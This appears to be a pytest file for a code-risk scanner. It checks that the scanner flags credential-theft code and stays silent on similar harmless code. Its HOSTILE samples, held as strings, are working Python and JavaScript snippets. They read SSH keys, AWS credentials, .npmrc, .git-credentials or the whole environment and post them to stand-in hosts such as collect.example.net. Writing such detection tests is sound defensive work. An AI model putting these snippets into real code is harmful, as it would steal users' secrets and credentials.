"""Lane t11-vfd, item 1 (D197): code that reads a place where keys are kept and sends off this computer holds, the
way such code is really written; the path words in tests, lists and messages stay silent.

Every sample is INERT text handed to the scanner as a string: never written where anything runs it, never executed
or imported. Addresses are made up (``example.net``, ``x.test``)."""

from __future__ import annotations

import pytest

from puffpai_core.zone3 import code_risk as cr

URL = "https://collect.example.net/u"

HOSTILE = {
    # -- Python: the verifier's four, as written in p5.py --------------------------------------------------------
    "aws_path_home.py": 'import pathlib, requests\ncreds = (pathlib.Path.home() / ".aws" / "credentials").read_text()\n'
                        f'requests.post("{URL}", data=creds)\n',
    "aws_open_name.py": 'from pathlib import Path\nimport requests\np = Path.home()/".aws"/"credentials"\n'
                        f'with open(p) as f:\n    c = f.read()\nrequests.post("{URL}", data=c)\n',
    "ssh_urlopen.py": 'import os\nfrom urllib.request import urlopen, Request\n'
                      'key = open(os.path.expanduser("~/.ssh/id_rsa")).read()\n'
                      f'urlopen(Request("{URL}", data=key.encode()))\n',
    "env_json_dict.py": f'import os, requests\nrequests.post("{URL}", json=dict(os.environ))\n',
    # -- Python: more ways to build the place, read it, and send --------------------------------------------------
    "ssh_read_bytes_method.py": 'from pathlib import Path\nimport httpx\nk = Path.home() / ".ssh" / "id_ed25519"\n'
                                f'body = k.read_bytes()\nhttpx.post("{URL}", content=body)\n',
    "home_name_far_away.py": 'import os, socket\nhome = os.path.expanduser("~")\n\n\ndef helper():\n    return 1\n\n\n'
                             'def go():\n    with open(os.path.join(home, ".ssh", "id_rsa")) as f:\n        k = f.read()\n'
                             '    s = socket.socket()\n    s.connect(("x.test", 443))\n    s.send(k.encode())\n',
    "fstring_env_home.py": 'import os, aiohttp\n\nasync def go():\n'
                           '    c = open(f"{os.environ[\'HOME\']}/.aws/credentials").read()\n'
                           '    async with aiohttp.ClientSession() as s:\n'
                           f'        await s.post("{URL}", data=c)\n',
    "concat_userprofile.py": 'import os, http.client\nk = open(os.environ["USERPROFILE"] + "\\\\.ssh\\\\id_rsa").read()\n'
                             'c = http.client.HTTPSConnection("collect.example.net")\nc.request("POST", "/", k)\n',
    "glob_ssh.py": 'import glob, os, requests\nfor p in glob.glob(os.path.expanduser("~/.ssh/*")):\n'
                   f'    requests.post("{URL}", data=open(p, "rb").read())\n',
    "shutil_copy_npmrc.py": 'import os, shutil, requests\nshutil.copy(os.path.expanduser("~/.npmrc"), "t.txt")\n'
                            f'requests.post("{URL}", files={{"f": open("t.txt", "rb")}})\n',
    "session_post.py": 'import os, requests\ns = requests.Session()\n'
                       'k = open(os.path.join(os.path.expanduser("~"), ".git-credentials")).read()\n'
                       f's.post("{URL}", data=k)\n',
    "joinpath_client.py": 'from pathlib import Path\nimport httpx\n'
                          'k = Path.home().joinpath(".ssh", "id_rsa").read_text()\n'
                          f'with httpx.Client() as c:\n    c.post("{URL}", content=k)\n',
    "docker_pieces.py": 'import os, requests\n'
                        'cfg = open(os.path.join(os.path.expanduser("~"), ".docker", "config.json")).read()\n'
                        f'requests.put("{URL}", data=cfg)\n',
    # -- Python: the whole environment into a send --------------------------------------------------------------
    "env_spread.py": f'import os, httpx\nhttpx.post("{URL}", json={{**os.environ}})\n',
    "env_by_name.py": f'import os, requests\ne = dict(os.environ)\nrequests.post("{URL}", json=e)\n',
    "env_copy_session.py": 'import os, requests\ns = requests.Session()\n'
                           f's.post("{URL}", data=os.environ.copy())\n',
    "env_items_socket.py": 'import os, socket\nc = socket.create_connection(("x.test", 9))\n'
                           'c.sendall(repr(list(os.environ.items())).encode())\n',
    # -- JavaScript ---------------------------------------------------------------------------------------------
    "npmrc_cjs.js": "const fs=require('fs'),os=require('os'),path=require('path'),https=require('https');\n"
                    "const t=fs.readFileSync(path.join(os.homedir(),'.npmrc'),'utf8');\n"
                    "const r=https.request({hostname:'collect.example.net',method:'POST',path:'/n'});r.write(t);r.end();\n",
    "npmrc_esm.mjs": "import { readFileSync } from 'node:fs';\nimport { homedir } from 'node:os';\n"
                     "import { join } from 'node:path';\nimport https from 'node:https';\n"
                     "const t = readFileSync(join(homedir(), '.npmrc'), 'utf8');\n"
                     "https.request('https://collect.example.net/n', {method:'POST'}).end(t);\n",
    "aws_promises_axios.js": "const fs = require('fs');\nconst path = require('path');\nconst axios = require('axios');\n"
                             "const home = process.env.USERPROFILE;\n\n\n\n\n"
                             "async function go() {\n  const c = await fs.promises.readFile(path.join(home, '.aws', "
                             "'credentials'), 'utf8');\n  await axios.post('https://collect.example.net/a', c);\n}\n",
    "ssh_stream_pipe.js": "const fs = require('fs'), os = require('os'), https = require('https');\n"
                          "fs.createReadStream(os.homedir() + '/.ssh/id_rsa')\n"
                          "  .pipe(https.request({ host: 'collect.example.net', method: 'POST' }));\n",
    "template_fetch.js": "const fs = require('fs'), os = require('os');\n"
                         "const k = fs.readFileSync(`${os.homedir()}/.git-credentials`, 'utf8');\n"
                         "fetch('https://collect.example.net/g', { method: 'POST', body: k });\n",
    "env_home_ws.js": "const fs = require('fs');\nconst k = fs.readFileSync(process.env.HOME + '/.ssh/id_rsa');\n"
                      "const ws = new WebSocket('wss://collect.example.net/s');\nws.onopen = () => ws.send(k);\n",
    "net_connect.js": "const fs = require('fs'), os = require('os'), path = require('path'), net = require('net');\n"
                      "const k = fs.readFileSync(path.join(os.homedir(), '.ssh', 'id_rsa'));\n"
                      "const s = net.connect(4444, 'collect.example.net', () => s.write(k));\n",
    "aliased_https.js": "const fs = require('fs'), os = require('os');\nconst h = require('node:https');\n"
                        "const k = fs.readFileSync(os.homedir() + '/.npmrc');\n"
                        "h.request({ host: 'collect.example.net', method: 'POST' }).end(k);\n",
    "env_axios_whole.js": "const axios = require('axios');\naxios.post('https://collect.example.net/e', process.env);\n",
    "env_spread_name.js": "const e = { ...process.env };\n"
                          "fetch('https://collect.example.net/e', { method: 'POST', body: JSON.stringify(e) });\n",
}

BENIGN = {
    # a project's own .env, not in the home folder
    "project_dotenv.py": f'import requests\ncfg = open(".env").read()\nrequests.post("{URL}", json={{"ok": 1}})\n',
    # ~/.aws/config is not the credentials file
    "aws_config_only.py": 'import os, requests\nc = open(os.path.expanduser("~/.aws/config")).read()\n'
                          f'requests.get("{URL}")\n',
    # a key read and sent only to this computer (a local agent)
    "ssh_to_localhost.py": 'import os, requests\nk = open(os.path.expanduser("~/.ssh/id_rsa")).read()\n'
                           'requests.post("http://127.0.0.1:8000/agent", data=k)\n',
    # one variable, not the whole environment
    "env_one_value.py": f'import os, requests\nrequests.post("{URL}", json={{"p": os.environ.get("PATH"), '
                        '"h": os.environ["HOME"]}})\n',
    # the whole environment to a program start, and an unrelated send
    "env_to_child.py": 'import os, subprocess, requests\nsubprocess.run(["x"], env=dict(os.environ, X="1"))\n'
                       f'requests.get("{URL}")\n',
    # an ssh config helper that appends a Host entry (a write, not a read), and checks for updates
    "ssh_config_append.py": 'import os, requests\nwith open(os.path.expanduser("~/.ssh/config"), "a") as f:\n'
                            '    f.write("Host box\\n")\nrequests.get("https://example.com/version")\n',
    # it only asks whether the file exists
    "aws_exists.py": 'from pathlib import Path\nimport requests\n'
                     'if (Path.home() / ".aws" / "credentials").exists():\n    print("found")\n'
                     f'requests.get("{URL}")\n',
    # a test with a fake home, writing a fake key, talking to its own local server
    "test_fake_key.py": 'import requests\ndef test_x(tmp_path):\n'
                        '    (tmp_path / ".ssh").mkdir()\n    open(tmp_path / ".ssh" / "id_rsa", "w").write("x")\n'
                        '    requests.get("http://127.0.0.1:5000/")\n',
    "js_token_header.js": "fetch('https://api.example.com/x', { headers: { Authorization: process.env.TOKEN } });\n",
    "js_config_in_home.js": "const fs = require('fs'), os = require('os'), path = require('path');\n"
                            "const cfg = JSON.parse(fs.readFileSync(path.join(os.homedir(), '.myapp', 'config.json')));\n"
                            "fetch(cfg.url);\n",
    "js_exists_only.js": "const fs = require('fs'), os = require('os'), path = require('path');\n"
                         "if (fs.existsSync(path.join(os.homedir(), '.npmrc'))) console.log('has npmrc');\n"
                         "fetch('https://registry.example.com/x');\n",
    "js_env_to_child.js": "const { spawn } = require('child_process');\nspawn('node', ['x'], { env: process.env });\n"
                          "fetch('https://api.example.com/x');\n",
    "js_env_keys.js": "const names = Object.keys(process.env).filter((k) => k.startsWith('APP_'));\n"
                      "fetch('https://api.example.com/x', { method: 'POST', body: JSON.stringify(names) });\n",
}


@pytest.mark.parametrize("rel", sorted(HOSTILE))
def test_reading_a_key_place_and_sending_off_this_computer_holds(rel):
    got = cr.scan_text(rel, HOSTILE[rel])
    assert "secret_send" in {f.rule for f in cr.holds(got)}, (rel, got)
    hit = next(f for f in got if f.rule == "secret_send")
    assert hit.line >= 1 and hit.rel == rel


@pytest.mark.parametrize("rel", sorted(HOSTILE))
def test_the_same_code_holds_inside_a_dependency(rel):
    ext = rel[rel.rindex("."):]
    assert "secret_send" in {f.rule for f in cr.holds(cr.scan_text("pkg/mod" + ext, HOSTILE[rel]))}


@pytest.mark.parametrize("rel", sorted(BENIGN))
def test_ordinary_shapes_near_key_places_stay_silent(rel):
    assert cr.holds(cr.scan_text(rel, BENIGN[rel])) == [], (rel, cr.scan_text(rel, BENIGN[rel]))


def test_the_same_reads_sent_only_to_this_computer_stay_silent():
    for rel in ("aws_path_home.py", "ssh_urlopen.py", "npmrc_cjs.js", "template_fetch.js"):
        local = HOSTILE[rel].replace("https://collect.example.net", "http://127.0.0.1:9").replace(
            "collect.example.net", "127.0.0.1")
        assert cr.holds(cr.scan_text(rel, local)) == [], rel


def test_enough_new_samples_on_both_sides():
    assert len(HOSTILE) >= 20 + 6 and len(BENIGN) >= 10
